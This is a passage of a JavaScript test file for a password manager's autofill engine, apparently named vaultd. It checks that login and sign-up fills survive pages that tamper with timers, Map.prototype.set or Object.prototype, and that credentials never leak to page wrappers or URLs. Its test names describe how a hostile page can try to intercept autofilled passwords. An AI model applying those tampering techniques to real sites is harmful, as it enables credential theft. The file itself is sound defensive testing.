  assert.deepEqual(got.site.slice(before), [form({ login: BANK_LOGIN }), form({ password: PASSWORD })]);
  assert.match(await own.textContent('#app'), /Welcome/);
  await own.close();
});

// EF5 (R1 R-a): no pristine frame (a consent manager wraps every way the fill makes it) and a replaced Date.now.
test('EF5 (R1 R-a): a consent manager that leaves no pristine frame beside a replaced Date.now: the page\'s native performance.now is the round\'s clock, the login goes through (EF4: tampered) and a round past its deadline still stops (late, deadline); with performance.now replaced too the fill is refused as before', async () => {
  const own = await tab('/r1?w=consentNow');
  const before = got.site.length;
  const x = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]' });
  assert.equal(x.armed, 'armed_password', 'EF4: tampered');
  assert.equal(x.slot.s, 'submitted');
  await own.waitForURL('**/submit');
  assert.equal(got.site.length, before + 1);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await own.close();

  // A round whose deadline (t: 0) has passed when the drop file is read: the fallback clock says so.
  const late = await tab('/r1?w=consentNow');
  const b2 = got.site.length;
  const r = await engineRound(late, { t: 0, selector: 'input[name=u]', creds: CREDS });
  assert.equal(r.armed, 'armed_password');
  assert.deepEqual(r.slot, { s: 'late', l: false, p: false, d: 'deadline' });
  assert.deepEqual(await values(late), []);
  assert.equal(got.site.length, b2);
  await late.close();

  const neither = await tab('/r1?w=consentNow&t=perf');
  const b3 = got.site.length;
  const y = await vaultdRound(neither, { mark: newMark(), selector: 'input[name=u]' });
  assert.equal(y.armed, 'tampered');
  assert.equal(got.site.length, b3);
  await neither.close();
});

// EF5 F24: the site's message that its challenge refused the send.
test('EF5 F24: a sign-up answered with the form again and the site\'s message that its challenge refused it ("There was an error validating recaptcha", "verify that you are not a robot") reads a challenge (cap: signup_unclear/captcha, no longer asked_again); a hidden one, another error and the protected-by notice do not', async () => {
  // SR-C L4: as whole words only: a Ukrainian or Polish maintenance banner ("роботи", "roboty": works) is no challenge.
  for (const [m, cap] of [['captcha', true], ['robot', true], ['hidden', false], ['taken', false], ['notice', false],
    ['', false], ['ua', false], ['pl', false], ['plrobot', true], ['uarobot', true], ['derobot', true]]) {
    const own = await tab('/su/refused?m=' + m);
    const pr = await probeSignup(own, newMark());
    assert.deepEqual([pr.pw, pr.cap], [true, cap], m);
    await own.close();
  }
});

test('SR-C M1: a page with an element named "1" and no frame builds the pristine realm (the proof reads the window\'s children only up to the first value that is not a window, never the element): beside a wrapped setTimeout the fill takes the frame\'s timer and keeps the frame, the sign-up and the login go through (2009248: no realm, refused page_builtins)', async () => {
  for (const q of ['', '?wrap=1']) {
    const own = await tab('/sr-c/id1' + q);
    assert.equal(await own.evaluate(() => window[1] instanceof HTMLParagraphElement), true,
      'the test must see window[1] reach the element');
    assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: NO_RULES }, q);
    const mark = newMark();
    let frames = null;
    const before = got.site.length;
    const r = await engineRound(own, { t: SIGNUP_TIME, mark, before: async (p) => { frames = await pristineFrames(p, mark); } });
    assert.deepEqual(r.armed, { a: 'armed_signup', d: '' }, q);
    assert.deepEqual(frames, q ? [{ display: 'none', h: 0 }] : [], `${q}: the frame stays only for its timer`);
    assert.equal(r.slot.s, 'submitted', q);
    await own.waitForURL('**/submit');
    assert.equal(got.site.length, before + 1, q);
    assert.ok(sent(got.site.at(-1)), `${q}: the site got the new password`);
    await own.close();
  }
  const login = await tab('/sr-c/id1?wrap=1&login=1');
  const m = newMark();
  let f = null;
  const x = await vaultdRound(login, { mark: m, selector: 'input[name=u]', between: async (p) => { f = await pristineFrames(p, m); } });
  assert.equal(x.armed, 'armed_password');
  assert.deepEqual(f, [{ display: 'none', h: 0 }], 'the login keeps the frame for its timer');
  assert.equal(x.slot.s, 'submitted');
  await login.waitForURL('**/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await login.close();
});

test('SR-C L3: a page that removes the pristine frame the fill takes its timer from no longer holds the fill at its first pause until vaultd reports the form sent: the fill function stops at its next check, empties what it filled, records error/page_builtins (nothing sent: a sign-up\'s record goes) and nothing is posted, also after the clear; a login likewise', async () => {
  const own = await tab('/sr-c/removed');
  const mark = newMark();
  const before = got.site.length;
  const t0 = Date.now();
  const r = await engineRound(own, { t: SIGNUP_TIME, mark });
  assert.deepEqual(r.armed, { a: 'armed_signup', d: '' });
  assert.ok(await own.evaluate(() => window.__removed >= 1), 'the test must see the page remove the frame');
  assert.deepEqual(r.slot, { s: 'error', l: false, p: false, d: 'page_builtins' }, '2009248: received until vaultd gave up');
  assert.ok(Date.now() - t0 < 4000, 'no stall');
  await sleep(1500);
  assert.equal(got.site.length, before, 'nothing posted, after the clear either');
  assert.deepEqual(await values(own), [], 'no value left');
  await own.close();

  const login = await tab('/sr-c/removed?login=1');
  const x = await vaultdRound(login, { mark: newMark(), selector: 'input[name=u]' });
  assert.equal(x.armed, 'armed_password');
  assert.deepEqual(x.slot, { s: 'error', l: false, p: false, d: 'page_builtins' });
  await sleep(1000);
  assert.equal(got.site.length, before, 'nothing posted');
  assert.deepEqual(await values(login), []);
  await login.close();
});

test('SR-C I1: getters a page put on Object.prototype under the names of init dictionary members the fill leaves out never see a value: every dictionary of the paste imitation and the decryption\'s parameters has no prototype; the sign-up and the login go through', async () => {
  const own = await tab('/sr-c/dict');
  const before = got.site.length;
  const r = await engineRound(own, { t: SIGNUP_TIME });
  assert.deepEqual(r.armed, { a: 'armed_signup', d: '' });
  assert.equal(r.slot.s, 'submitted');
  await own.waitForURL('**/submit');
  assert.equal(got.site.length, before + 1);
  assert.ok(sent(got.site.at(-1)), 'the site got the new password');
  assert.equal(await own.evaluate(() => localStorage.getItem('seen')), null, '2009248: the login and the new password');
  await own.evaluate(() => localStorage.clear());
  await own.close();
  const login = await tab('/sr-c/dict?login=1');
  const x = await vaultdRound(login, { mark: newMark(), selector: 'input[name=u]' });
  assert.equal(x.slot.s, 'submitted');
  await login.waitForURL('**/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.equal(await login.evaluate(() => localStorage.getItem('seen')), null);
  await login.evaluate(() => localStorage.clear());
  await login.close();
});

test('SR-C I3: a read with the cancel mark (CFG.c) sets it before it reads, so a slot still "armed" then is final: a drop file uploaded afterwards is never decrypted, the slot says late (cancelled), nothing is filled or sent', async () => {
  const own = await tab('/su/one');
  const mark = newMark();
  const key = crypto.randomBytes(32);
  const cfg = { o: [SITE], k: key.toString('base64'), r: 1, s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: mark,
    w: WORDS, v: 'signup', t: SIGNUP_TIME };
  assert.deepEqual(await run(own, SRC.arm, cfg, null), { a: 'armed_signup', d: '' });
  const before = got.site.length;
  assert.deepEqual(await run(own, SRC.read, { s: cfg.s, peek: true, m: mark, c: true }),
    { s: 'armed', l: false, p: false, d: '' });
  assert.equal(await own.evaluate((m) => window[m + '-c'], mark), true, 'the cancel mark');
  const slot = await dropAndRead(own, cfg, key, NEW.u, NEW.p);
  assert.deepEqual(slot, { s: 'late', l: false, p: false, d: 'cancelled' });
  await sleep(500);
  assert.equal(got.site.length, before, 'nothing sent');
  assert.ok(!(await values(own)).some((v) => v === NEW.u || v === NEW_PW), 'nothing filled');
  await own.close();
});

// EF6: a login's probe as vaultd runs it in a login's watch since EF6: with the word lists and CFG.l (lo, ls; nq, st).
const probeLogin = (p, mark) => run(p, SRC.probe, { o: [SITE], m: mark, w: WORDS, l: true });
async function probeLoginUntil(p, mark, ok, ms = 5000) {
  let last = null;
  for (const end = Date.now() + ms; Date.now() < end; await sleep(250)) {
    last = await probeLogin(p, mark).catch(() => null);
    if (last && ok(last)) break;
  }
  return last;
}
// The probe's EF6 reads and the old ones they go with.
const ef6 = (pr) => ({ pw: pr.pw, kept: pr.kept, mv: pr.mv, nq: pr.nq, st: pr.st, ...('rz' in pr ? { rz: pr.rz } :
  { ls: pr.ls, lo: pr.lo }) });

test('EF6 F27: a send that nothing answered (no request, no navigation, the filled fields as the fill left them, no error) reads nq and st (no_effect at the end of the watch: never form_stays, rejected or login_rejected); a request (nq false) or an error message (st false) is the site\'s answer; a sign-up and a login', async () => {
  for (const [act, nq, st] of [['none', true, true], ['fetch', false, true], ['error', true, false]]) {
    const own = await tab('/ef6/quiet?act=' + act);
    const mark = newMark();
    const before = got.site.length;
    const r = await signupRound(own, { mark });
    assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' }, act);
    await sleep(600); // the observers report ~50 ms after a request ends; the watch reads for 15 s
    assert.deepEqual(ef6(await probeSignup(own, mark)), { pw: true, kept: true, mv: false, nq, st, rz: false }, act);
    assert.equal(got.site.length, before + (act === 'fetch' ? 1 : 0), act);
    await clearPage(own, mark);
    await own.close();
  }
  for (const [act, nq, st] of [['none', true, true], ['fetch', false, true]]) {
    const own = await tab('/ef6/quiet?login=1&act=' + act);
    const mark = newMark();
    const r = await vaultdRound(own, { mark, selector: 'input[name=u]' });
    assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' }, act);
    await sleep(600);
    assert.deepEqual(ef6(await probeLogin(own, mark)),
      { pw: true, kept: true, mv: false, nq, st, ls: false, lo: false }, `login ${act}`);
    await clearPage(own, mark);
    await own.close();
  }
});

test('EF6 F28: a sign-up the site takes and answers by emptying every field, the e-mail too, without a word reads rz (signup_unclear/form_reset, the record kept); with a message, or with the fields kept, it does not', async () => {
  for (const [act, rz] of [['reset', true], ['resetmsg', false], ['fetch', false]]) {
    const own = await tab('/ef6/quiet?act=' + act);
    const mark = newMark();
    const before = got.site.length;
    const r = await signupRound(own, { mark });
    assert.equal(r.slot.s, 'submitted', act);
    const pr = await probeSignupUntil(own, mark, (x) => !x.nq);
    assert.deepEqual([pr.pw, pr.kept, pr.rz, pr.st], [true, true, rz, act === 'fetch'], act);
    assert.equal(got.site.length, before + 1, act);
    assert.ok(sent(got.site.at(-1)), `${act}: the site got the new password`);
    await clearPage(own, mark);
    await own.close();
  }
});

test('EF6 F27: a field a framework empties once after the fill (a late mount) gets the value once more and the form goes out with the whole password (2009248: not_accepted/value_reset); a field that cuts the password to another length is not_accepted/value_reset, nothing sent, emptied; a login likewise', async () => {
  const own = await tab('/ef6/reset?once=1');
  const before = got.site.length;
  const r = await engineRound(own, { t: SIGNUP_TIME });
  assert.equal(r.slot.s, 'submitted');
  await own.waitForURL('**/submit');
  assert.equal(got.site.length, before + 1);
  assert.equal(new URLSearchParams(got.site.at(-1)).get('password'), NEW_PW, 'the whole new password');
  await own.close();

  const cut = await tab('/ef6/reset?cut=1');
  const r2 = await engineRound(cut, { t: SIGNUP_TIME });
  assert.deepEqual(r2.slot, { s: 'not_accepted', l: true, p: true, d: 'value_reset' });
  await sleep(300);
  assert.equal(got.site.length, before + 1, 'nothing sent');
  assert.deepEqual(await values(cut), []);
  await cut.close();

  const login = await tab('/ef6/reset?login=1&once=1');
  const x = await vaultdRound(login, { mark: newMark(), selector: 'input[name=u]' });
  assert.equal(x.slot.s, 'submitted');
  await login.waitForURL('**/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await login.close();
});

test('EF6 F25: the site\'s login step drawn anew after the password round reads ls (login_rejected/login_step when no request followed: nq; timeout/login_step after one), never rejected or done; after the login step it reads ls (login_rejected/login_step), never login_sent; a logged-in page does not', async () => {
  const twoRounds = async (q) => {
    const own = await tab('/ef6/steps' + q);
    const mark = newMark();
    const r1 = await vaultdRound(own, { mark, selector: '#ident' });
    assert.deepEqual(r1.slot, { s: 'submitted', l: true, p: false, d: '' }, q);
    await own.waitForSelector('#pw');
    const r2 = await vaultdRound(own, { mark, r: 2, selector: '#pw' });
    assert.deepEqual(r2.slot, { s: 'submitted', l: false, p: true, d: '' }, q);
    return { own, mark };
  };
  for (const [q, nq, posts] of [['?back=nosend', true, 0], ['?back=send', false, 1]]) {
    const before = got.site.length;
    const { own, mark } = await twoRounds(q);
    await own.waitForSelector('#ident');
    const pr = await probeLoginUntil(own, mark, (x) => x.nq === nq);
    assert.deepEqual(ef6(pr), { pw: false, kept: false, mv: false, nq, st: false, ls: true, lo: false }, q);
    assert.equal(got.site.length, before + posts, q);
    await own.close();
  }
  const { own: done, mark: dm } = await twoRounds('');
  await done.waitForSelector('text=Welcome back');
  assert.deepEqual(ef6(await probeLogin(done, dm)).ls, false, 'the logged-in page');
  await done.close();

  const one = await tab('/ef6/steps?back=1');
  const m1 = newMark();
  const r = await vaultdRound(one, { mark: m1, selector: '#ident' });
  assert.equal(r.slot.s, 'submitted');
  await sleep(400);
  const p1 = await probeLogin(one, m1);
  assert.deepEqual([p1.pw, p1.lg, p1.kept, p1.ls], [false, false, false, true], 'the identifier step drawn anew');
  await one.close();
});

test('EF6 (F20\'s class): after a password round, a page that offers a log-in and shows no log-out control reads lo (timeout/logged_out, never done); a page with a log-out control does not', async () => {
  for (const [q, lo] of [['', true], ['?user=1', false]]) {
    const own = await tab('/forum/home' + q);
    const pr = await probeLogin(own, newMark());
    assert.deepEqual([pr.pw, pr.lo, pr.ls], [false, lo, false], q);
    await own.close();
  }
});

test('EF6 (F15\'s login side): a login whose page patches the form back to its own markup (the fill\'s marks dropped) and sends it natively 3 s later: while it waits the same document shows the password field, neither kept nor moved (the watch decides nothing there, never rejected/asked_again early), then the next page', async () => {
  const own = await tab('/ef6/pending-login');
  const mark = newMark();
  const before = got.site.length;
  const r = await vaultdRound(own, { mark, selector: 'input[name=u]' });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  const w = await probeLogin(own, mark);
  assert.deepEqual([w.pw, w.kept, w.mv, w.st], [true, false, false, false], 'the waiting document');
  assert.equal(got.site.length, before, 'nothing sent yet');
  await own.waitForURL('**/submit', { timeout: 8000 });
  const pr = await probeLoginUntil(own, mark, (x) => x.mv && x.rs);
  assert.deepEqual([pr.pw, pr.mv], [false, true]);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await own.close();
});

test('EF6 (F27\'s send controls) and SR-D M1: a "More..." button without a type inside the consent box\'s label is never the send control while the form has its own; a form without a control of its own is still sent by requestSubmit, never by a control beside it that reads as nothing: a step\'s "Next" (the page ignores the submission: nothing sent, nq and st, no_effect), a panel\'s close "×" or "Pay now" (never pressed; the panel\'s own submit handler posts the sign-up), a "Next" that would send a GET form by submit() (form_method, nothing sent, no value in the URL), a "Next" beside a required field left empty (form_invalid, nothing sent)', async () => {
  const before = got.site.length;
  const more = await tab('/ef6/more');
  const r2 = await engineRound(more, { t: SIGNUP_TIME });
  assert.equal(r2.slot.s, 'submitted');
  await more.waitForURL('**/submit');
  assert.equal(got.site.length, before + 1);
  assert.ok(sent(got.site.at(-1)), 'the site got the new password');
  await more.close();

  const own = await tab('/ef6/next');
  const mark = newMark();
  const r = await signupRound(own, { mark });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  await sleep(600);
  const pr = await probeSignup(own, mark);
  assert.deepEqual([pr.pw, pr.kept, pr.mv, pr.nq, pr.st], [true, true, false, true, true], 'no_effect, honestly');
  assert.equal(got.site.length, before + 1, '"Next" never pressed: nothing sent (1fd4519: pressed)');
  await clearPage(own, mark);
  await own.close();

  for (const q of ['close', 'pay']) {
    const panel = await tab('/sr-d/panel?x=' + q);
    const m = newMark();
    const x = await signupRound(panel, { mark: m });
    assert.deepEqual(x.slot, { s: 'submitted', l: true, p: true, d: '' }, q);
    await panel.waitForSelector('text=Check your e-mail');
    assert.deepEqual(got.site.slice(before + 1).map((b) => b.split('|')[0]), ['signup'], `${q}: only the sign-up`);
    assert.ok(sent(got.site.at(-1)), `${q}: the site got the new password`);
    got.site.length = before + 1;
    await panel.close();
  }

  const getnext = await tab('/sr-d/getnext');
  const g = await signupRound(getnext, { mark: newMark() });
  // The GET is refused before anything leaves, as on 2009248 (1fd4519: the password in the URL); since SR-D L3 the slot
  // says submitted with the detail (the page's own submit handlers ran first), so vaultd keeps the record.
  assert.deepEqual(g.slot, { s: 'submitted', l: true, p: true, d: 'form_method' }, '1fd4519: the password in the URL');
  await sleep(300);
  assert.equal(got.site.length, before + 1, 'nothing sent');
  assert.ok(!getnext.url().includes(encodeURIComponent(NEW_PW)) && !getnext.url().includes(NEW_PW), 'the URL clean');
  assert.deepEqual(await values(getnext), [], 'emptied');
  await getnext.close();

  const req = await tab('/sr-d/required');
  await req.fill('input[name=email]', LOGIN);
  const q = await signupRound(req, { mark: newMark() });
  assert.deepEqual(q.slot, { s: 'not_accepted', l: false, p: true, d: 'form_invalid' }, '1fd4519: no_effect');
  await sleep(300);
  assert.equal(got.site.length, before + 1, 'nothing sent');
  await req.close();
});

test('SR-D L2: a page\'s wrapper of Map.prototype.set beside a wrapped timer never gets a value: the refill keeps what it filled by index in a table without a prototype (1fd4519: the wrapper got the login and the password); the sign-up and the login go through', async () => {
  const own = await tab('/sr-d/mapset');
  const before = got.site.length;
  const r = await engineRound(own, { t: SIGNUP_TIME });
  assert.equal(r.slot.s, 'submitted');
  await own.waitForURL('**/submit');
  assert.equal(got.site.length, before + 1);
  assert.ok(sent(got.site.at(-1)), 'the site got the new password');
  assert.equal(await own.evaluate(() => localStorage.getItem('mapset')), null);
  await own.evaluate(() => localStorage.clear());
  await own.close();
  const login = await tab('/sr-d/mapset?login=1');
  const x = await vaultdRound(login, { mark: newMark(), selector: 'input[name=u]' });
  assert.equal(x.slot.s, 'submitted');
  await login.waitForURL('**/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.equal(await login.evaluate(() => localStorage.getItem('mapset')), null);
  await login.evaluate(() => localStorage.clear());
  await login.close();
});

test('SR-D L3: in a sign-up, once the control was clicked and the page\'s own handlers ran, the page function never says "nothing sent": a wizard that posted the form and turned the password field into its next step\'s text field, and a GET form whose handler posted with fetch before the page function stopped the native submission, record submitted with the detail (wrong_control, form_method: vaultd keeps the record, signup_unclear), and the site did get the new password (2009248 and 1fd4519: not_accepted, no_submit, the record deleted)', async () => {
  for (const [q, d] of [['?wizard=1', 'wrong_control'], ['?get=1', 'form_method']]) {
    const own = await tab('/sr-d/after' + q);
    const before = got.site.length;
    const r = await signupRound(own, { mark: newMark() });
    assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d }, q);
    for (let i = 0; i < 20 && got.site.length === before; i++) await sleep(100);
    assert.equal(got.site.length, before + 1, q);
    assert.ok(sent(got.site.at(-1)), `${q}: the site got the new password`);
    assert.ok(!own.url().includes(encodeURIComponent(NEW_PW)) && !own.url().includes(NEW_PW), `${q}: the URL clean`);
    await own.close();
  }
});

test('EF7 F34: a login whose send a challenge held (a challenge provider\'s frame came up after the send, the form still shown, the login never posted, no error of the site) reads cap and ck without em (captcha/password_form, never rejected); a checkbox that was there before the send, beside a wrong password the site answered, reads no ck (rejected as before); a form the page emptied with no request after the send reads nq without st (timeout/no_request, never rejected); SR-D L1: the site\'s error "Incorrect e-mail or password." with a challenge drawn only after it reads em (rejected, as on eb9432f)', async () => {
  const cases = [['challenge', { cap: true, ck: true, nq: false, em: false }, 0],
    ['before', { cap: true, ck: false, nq: false }, 1], ['empty', { cap: false, ck: false, nq: true, st: false }, 0],
    ['wrongpw', { cap: true, ck: true, nq: false, em: true }, 1]];
  for (const [mode, want, posts] of cases) {
    const own = await tab('/ef7/login?mode=' + mode);
    const mark = newMark();
    const before = got.site.length;
    const r = await vaultdRound(own, { mark, selector: 'input[name=u]' });
    assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' }, mode);
    const pr = await probeLoginUntil(own, mark, (x) => (want.nq ? true : !x.nq) && x.cap === want.cap, 4000);
    await sleep(300);
    const p2 = await probeLogin(own, mark);
    const pick = Object.fromEntries(Object.keys(want).map((k) => [k, p2[k]]));
    assert.deepEqual([p2.pw, pick], [true, want], `${mode}: ${JSON.stringify(pr)}`);
    assert.equal(got.site.length, before + posts, mode);
    await clearPage(own, mark);
    await own.close();
  }
});

test('EF7 F36: a sign-up whose send leads to a bare answer, not a page (a 403 JSON body {"success":false}, a bare "Forbidden" text: the browser shows them as such), reads bd (signup_unclear/raw_answer, never signed_up, the record kept); a welcome page does not', async () => {
  for (const [ct, bd] of [['json', true], ['text', true], ['echo', true], ['html', false]]) {
    const own = await tab('/ef7/su?ct=' + ct);
    const mark = newMark();
    const before = got.site.length;
    const r = await signupRound(own, { mark });
    assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' }, ct);
    await own.waitForURL('**/ef7/answer**');
    await own.waitForLoadState('load');
    const pr = await probeSignupUntil(own, mark, (x) => x.mv && x.rs);
    assert.deepEqual([pr.pw, pr.mv, pr.bd], [false, true, bd], ct);
    assert.equal(got.site.length, before + 1, ct);
    assert.ok(sent(got.site.at(-1)), `${ct}: the site got the new password`);
    await own.close();
  }
});

test('EF8 F33: a login answered by an interim page with an HTTP error status (429, a rate limit\'s challenge that posts the form again 1.5 s later) reads es there (never done: the watch goes on), then the site\'s answer, the form again with "Incorrect e-mail or password.", reads pw on a new page (rejected/asked_again); a right password answered by a redirect to a slow home page with a log-out link reads no es, loaded, so (done as before)', async () => {
  const run = rand(4);
  const own = await tab(`/ef8/login?run=${run}`);
  const mark = newMark();
  const before = got.site.length;
  const r = await vaultdRound(own, { mark, selector: 'input[name=u]' });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  const interim = await probeLoginUntil(own, mark, (x) => x.es && x.rs, 4000);
  assert.deepEqual([interim.pw, interim.mv, interim.es, interim.lo], [false, true, true, false], 'the interim page');
  const answer = await probeLoginUntil(own, mark, (x) => x.pw && x.rs, 6000);
  assert.deepEqual([answer.pw, answer.kept, answer.mv, answer.es, answer.nq], [true, false, true, false, false],
    "the site's answer");
  assert.equal(got.site.length, before + 2, 'posted twice: by the fill, then by the interim page');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the second post carried the same form');
  await own.close();

  const ok = await tab(`/ef8/login?run=${rand(4)}&ok=1`);
  const m2 = newMark();
  const x = await vaultdRound(ok, { mark: m2, selector: 'input[name=u]' });
  assert.equal(x.slot.s, 'submitted');
  await ok.waitForURL('**/ef8/home');
  const home = await probeLoginUntil(ok, m2, (p) => p.rs && p.mv, 6000);
  assert.deepEqual([home.pw, home.es, home.rs, home.lo], [false, false, true, false], 'the home page');
  await ok.close();
});

test('EF8 SR-D L1: real logins keep done: a next page that never finishes loading reads mv without es (done at the end, as before EF8: the loading rule is gone), and a single-page app served with HTTP 404 that logs in with fetch reads no es (its own document, stamped by the fill, predates the send: es counts only a new document)', async () => {
  const hang = await tab('/sr-d/hanging');
  const m1 = newMark();
  const a = await vaultdRound(hang, { mark: m1, selector: 'input[name=u]' });
  assert.equal(a.slot.s, 'submitted');
  await hang.waitForURL('**/sr-d/home', { waitUntil: 'commit' });
  await sleep(800);
  const h = await probeLogin(hang, m1);
  assert.deepEqual([h.pw, h.mv, h.es, h.lo, h.rs], [false, true, false, false, false], 'loading, never done before EF8');
  await hang.close();

  const spa = await tab('/sr-d/soft404');
  const m2 = newMark();
  const b = await vaultdRound(spa, { mark: m2, selector: 'input[name=u]' });
  assert.equal(b.slot.s, 'submitted');
  await spa.waitForSelector('text=Welcome back');
  const s = await probeLogin(spa, m2);
  assert.deepEqual([s.pw, s.mv, s.es, s.rs], [false, true, false, true], 'b7f206f: es on its own 404 document');
  await spa.close();
});
